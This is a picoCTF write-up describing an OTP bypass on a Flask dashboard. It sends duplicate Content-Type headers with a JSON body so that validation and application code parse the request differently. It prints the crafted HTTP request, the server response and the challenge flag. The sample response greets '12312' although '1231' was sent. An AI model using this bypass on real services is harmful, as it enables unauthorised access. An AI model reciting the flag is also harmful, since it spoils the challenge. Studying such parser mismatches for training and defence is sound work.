# picoCTF Writeup: OTP Bypass via Request Mangling

# Challenge Overview

The challenge presents a dashboard protected by an OTP (One-Time Password) verification mechanism. A valid session cookie is already provided, but access to the dashboard requires submitting a correct OTP via an HTTP POST request. The objective is to bypass the OTP validation and retrieve the flag.

# Initial Observation

A normal request to the /dashboard endpoint looks like:
```
POST /dashboard HTTP/1.1
Content-Type: application/x-www-form-urlencoded

otp=1231
```
Submitting an incorrect OTP results in access denial, confirming that OTP validation is enforced on the server side.

# Vulnerability Identification

The server response headers reveal:
```
Server: Werkzeug/3.0.1 Python/3.8.10
```
This indicates a Flask/Werkzeug backend. Flask parses request data differently based on the Content-Type header:

application/x-www-form-urlencoded → parsed using request.form

application/json → parsed using request.get_json()

If validation logic and application logic rely on different parsers, request mangling can be used to bypass checks.

# Exploitation Technique: Content-Type Confusion

The vulnerability is exploited by:

Sending multiple Content-Type headers

Supplying a JSON request body instead of form data

Malicious Request
```
POST /dashboard HTTP/1.1
Host: titan.picoctf.net:54453
Content-Type: application/x-www-form-urlencoded
Content-Type: application/json
Cookie: session=<valid_session_cookie>

{"otp":"1231"}
```
# Why This Works

OTP validation logic uses:

otp = request.form.get("otp")


Since the request body is JSON, request.form is empty, causing the OTP check to be skipped or mishandled.

Dashboard logic uses:

data = request.get_json()
user = data["otp"]


The JSON body is parsed correctly, and the OTP value is trusted.

As a result, OTP validation is bypassed while the application continues processing the request.

Server Response
```
HTTP/1.1 200 OK

Welcome, 12312 you sucessfully bypassed the OTP request.
Your Flag: picoCTF{#0TP_Bypvss_SuCc3$S_6bffad21}
```
# Flag
```
picoCTF{#0TP_Bypvss_SuCc3$S_6bffad21}
```
# Key Takeaways

Request mangling exploits inconsistencies in request parsing

Content-Type confusion is a common authentication bypass technique

Flask applications are vulnerable when validation and usage rely on different request parsers

# Attack Category

Request Mangling

Content-Type Confusion

Authentication Bypass